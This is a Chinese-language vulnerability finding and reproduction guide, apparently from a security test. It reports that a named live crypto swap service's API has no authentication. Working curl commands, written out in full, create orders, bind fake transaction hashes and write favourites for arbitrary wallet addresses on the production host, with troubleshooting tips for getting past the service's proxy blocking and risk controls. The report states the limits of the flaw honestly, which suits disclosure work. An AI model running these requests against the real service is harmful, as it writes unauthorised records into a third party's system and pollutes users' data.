# math_swap 接口零鉴权（URL 路径 address 即身份）

> 同一根因（身份 = 路径里的 address，服务端不校验归属）下已实测两个接口族：
> **订单面**（orders / create_order / update_hash，finding#183，medium）
> **收藏面**（star / star_list，finding#191，low，仅 UI 完整性，不涉及资金）

## 结论

`/api/v1/math_swap/{chain_type}/{chain_id}/{address}/*` 这组接口不校验会话、Token、钱包签名，
也不校验路径里的 address 属于谁。身份 = 路径里的地址字符串。

### 订单面（已实测）

1. `create_order` —— 为任意地址创建真实落库的 swap 订单；
2. `update_hash` —— 无签名把任意（含伪造的）交易哈希绑定到该订单；
3. `orders` —— 回读到刚写入的记录（写入→回读闭环）。

### 收藏面（已实测）

4. `star` —— 未认证为任意地址的收藏桶写入/删除代币（同一 token 连发两次为 toggle）；
5. `star_list` —— 未认证回读任意地址的收藏列表，按路径 address 分桶、无会话维度。

### 已实测做不到的（如实边界，写报告必须带上）

- 跨地址改写他人订单 → `Order not found.`（以 chain_type/chain_id/address 定位）；
- 伪造哈希把订单刷成 success → 后端核链，一直 pending；
- 动资金 → 该产品无提现/下发接口。

影响定性：非预期写入 / 订单与收藏记录污染 / UI 完整性 / 社工面。订单面 medium，收藏面 low。

## 前置

- 直接可达 `https://swap.mathwallet.org`（Akamai 前置），无需任何账号；
- 任意 `0x` + 40 hex 地址字符串两个（一个打正例、一个打负例）；
- 普通浏览器 UA；`Accept: application/json`；
- 本机有代理时务必 `--noproxy '*'`，否则改源 IP / 代理页会造成假阴性。

## 复现步骤（curl）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://swap.mathwallet.org/api/v1/math_swap/evm/56'
A='0xfeedfacefeedfacefeedfacefeedfacefeedface'      # 正例地址（明显假地址即可）
B='0x0badf00d0badf00d0badf00d0badf00d0badf00d'        # 负例地址
USDT='0x55d398326f99059ff775485246999027b3197955'     # BSC USDT
TOK='0xf218184af829cf2b0019f8e6f0b2423498a36983'      # BSC MATH

# ===== A. 订单面 =====

# 0) 基线：无凭据也正常返回，且该地址名下为空
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' "$BASE/$A/orders"
# 200 {"data":[],"code":0}

# 1) 以任意地址身份创建订单（amount 为 UI 小数位，不是 wei）
curl -sS --noproxy '*' -A "$UA" -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  "$BASE/$A/create_order?autoSlippage=true&slippage=0.5" \
  --data "from_token_address=$USDT&to_token_address=$TOK&amount=1000"
# 200 {"order_no":"<ORDER_NO>","code":0,"data":{"router_result":{...}}}

# 2) 无签名绑定任意交易哈希
ORDER_NO='<上一步返回 order_no>'
curl -sS --noproxy '*' -A "$UA" -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  "$BASE/$A/update_hash" \
  --data "order_no=$ORDER_NO&hash=0x1212121212121212121212121212121212121212121212121212121212121212"
# 200 {"data":{"success":true},"code":0}

# 3) 回读对账（这一步才算实锤）
curl -sS --noproxy '*' -A "$UA" "$BASE/$A/orders"
# 200 {"data":[{"order_no":"<ORDER_NO>","hash":"0x1212...","status":"pending",
#              "from_token":{"...USDT","amount":1000}}],"code":0}

# 4a) 负控一：换地址提交同一 order_no → 不能被跨地址改写
curl -sS --noproxy '*' -A "$UA" -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  "$BASE/$B/update_hash" --data "order_no=$ORDER_NO&hash=0x9999..."
# 200 {"data":{},"message":"Order not found.","code":-1}

# 4b) 负控二：写入一条真实但无关的 BSC 交易哈希，然后轮询状态
curl -sS --noproxy '*' -A "$UA" "$BASE/$A/order?order_no=$ORDER_NO"
# 60s 内 status 始终 pending ⇒ 后端核链，刷不成 success

# ===== B. 收藏面 =====

# 5) 基线：任意地址的收藏桶（无凭据可读）
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' "$BASE/$A/star_list"
# 200 {"data":[],"message":"","code":0}

# 6) 未认证写入：为不属于自己的地址 A 加收藏（token_address 必须在服务端注册表内）
curl -sS --noproxy '*' -A "$UA" -X POST \
  -H 'Accept: application/json' -H 'Referer: https://swap.mathwallet.org/' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  "$BASE/$A/star" --data "token_address=$TOK"
# 200 {"data":{"success":true},"message":"","code":0}

# 7) 回读对账（写入持久化）
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' "$BASE/$A/star_list"
# 200 {"data":[{"name":"MATH Token","symbol":"MATH","address":"0xf218…6983","price":"0.0212291…","balance":"0"}],"code":0}

# 8) 分桶证明：另一个地址的收藏桶仍为空 ⇒ 列表按路径 address 隔离，无会话维度
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' "$BASE/$B/star_list"
# 200 {"data":[],"message":"","code":0}

# 9) toggle：对同一 token 再 POST 一次 → 该 token 从 star_list 消失（加→删）
curl -sS --noproxy '*' -A "$UA" -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  "$BASE/$A/star" --data "token_address=$TOK"
```

## 判据

| 观察 | 判定 |
|---|---|
| 无 Cookie/Authorization 下 `orders`/`star_list` 返回 200 且 `data:[...]` | 接口零鉴权，身份由路径 address 决定 |
| `create_order` 返回 `code:0` + `order_no` | 订单真实落库 |
| `update_hash` 返回 `data.success:true` | 无签名可写交易哈希 |
| 回读 `orders` 命中该 order_no/hash | 写入→回读闭环，实锤 |
| `star` 返回 `data.success:true` 且 `star_list` 能读到该 token | 收藏写入落库，实锤 |
| 另一个地址 `star_list` 为空 | 收藏按路径地址分桶，非会话维度 |
| 同一 token 二次 `star` 后消失 | toggle 语义（加/删） |
| 换地址同 order_no → `Order not found.` | 非跨账号 IDOR，不夸大 |
| 真实但无关 hash 后 status 仍 pending | 不能伪造成交状态 |

## 失败排查

- HTTP 400/空包：走了代理或 Akamai 拦截 → `--noproxy '*'` 直连重试，固定 UA。
- `star` 返回 `Invalid parameters`：`token_address` 不在服务端 token 注册表内，换已上线代币（如 BSC MATH、BSC USDT）。
- `create_order` 返回 `code=82112`：风控拒绝，多因金额偏离报价 >90%。改成贴近真实报价的小额。
- `amount` 写成 wei（18 位整数）会失败，按 UI 小数位填。
- 只看 HTTP 200 不够，必须看 body 的 `code` / `message`。

## 复现记录

订单面：2026-11-10 08:27 UTC，执行机 python requests 直连，全程无 cookie/Authorization；
订单号 `b662559e1ad5c4b8`，写入 hash `0x1212…1212`，回读 status=pending。
落盘：`tasks/235/i7743/repro_20261110_082715.json`。

收藏面：2026-11-10 08:39–08:44 UTC，python requests 经平台 HTTP 代理直连（server: nginx/1.20.1，
响应无 Set-Cookie）；地址 `0xfeedface…` 的收藏桶被写入 MATH 并回读成功，地址 `0x0badf00d…`
的桶为空；同一 token 二次 POST 后从列表消失。
落盘：`tasks/235/i7958/resp_star_*.txt`、`resp_star_list_*.txt`、`repro_7958_20261110.json`。